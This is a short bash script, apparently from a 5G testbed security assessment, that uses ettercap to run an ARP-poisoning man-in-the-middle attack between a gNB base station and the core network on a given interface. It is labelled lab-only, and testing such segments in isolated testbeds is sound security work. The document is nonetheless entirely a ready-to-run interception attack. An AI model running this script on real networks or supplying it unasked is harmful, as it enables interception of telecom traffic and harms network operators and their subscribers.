#!/usr/bin/env bash
# Demonstrate on-path (ARP MitM) feasibility on the RAN<->core segment.
# LAB USE ONLY — run inside the isolated testbed bridge.
set -euo pipefail
IFACE="${1:?usage: ettercap_ran_core_mitm.sh <iface> <gnb_ip> <core_ip>}"
GNB_IP="${2:?gnb ip required}"
CORE_IP="${3:?core ip required}"
echo "[!] Lab-only ARP MitM between ${GNB_IP} (gNB) and ${CORE_IP} (core) on ${IFACE}"
echo "[!] Ctrl-C to stop. Traffic is relayed, not dropped."
ettercap -T -q -i "${IFACE}" -M arp:remote "/${GNB_IP}//" "/${CORE_IP}//"
